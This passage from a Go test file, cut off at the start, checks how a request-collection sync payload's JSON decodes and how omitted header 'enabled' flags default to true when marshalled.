		t.Errorf("conflict msg = %q", ce.Error())
	}
}

func TestSyncPayload_JSONDecodeDefaults(t *testing.T) {
	raw := `{"collection":"c","requests":[{"name":"r","method":"GET","url":"/x","headers":[{"key":"A","value":"1"}]}]}`
	var p SyncPayload
	if err := json.Unmarshal([]byte(raw), &p); err != nil {
		t.Fatal(err)
	}
	if p.Requests[0].Headers[0].Enabled != nil {
		t.Fatal("enabled should be nil when omitted")
	}
	if got := marshalSyncKV(p.Requests[0].Headers); got != `[{"key":"A","value":"1","enabled":true}]` {
		t.Errorf("marshalSyncKV = %s", got)
	}
}
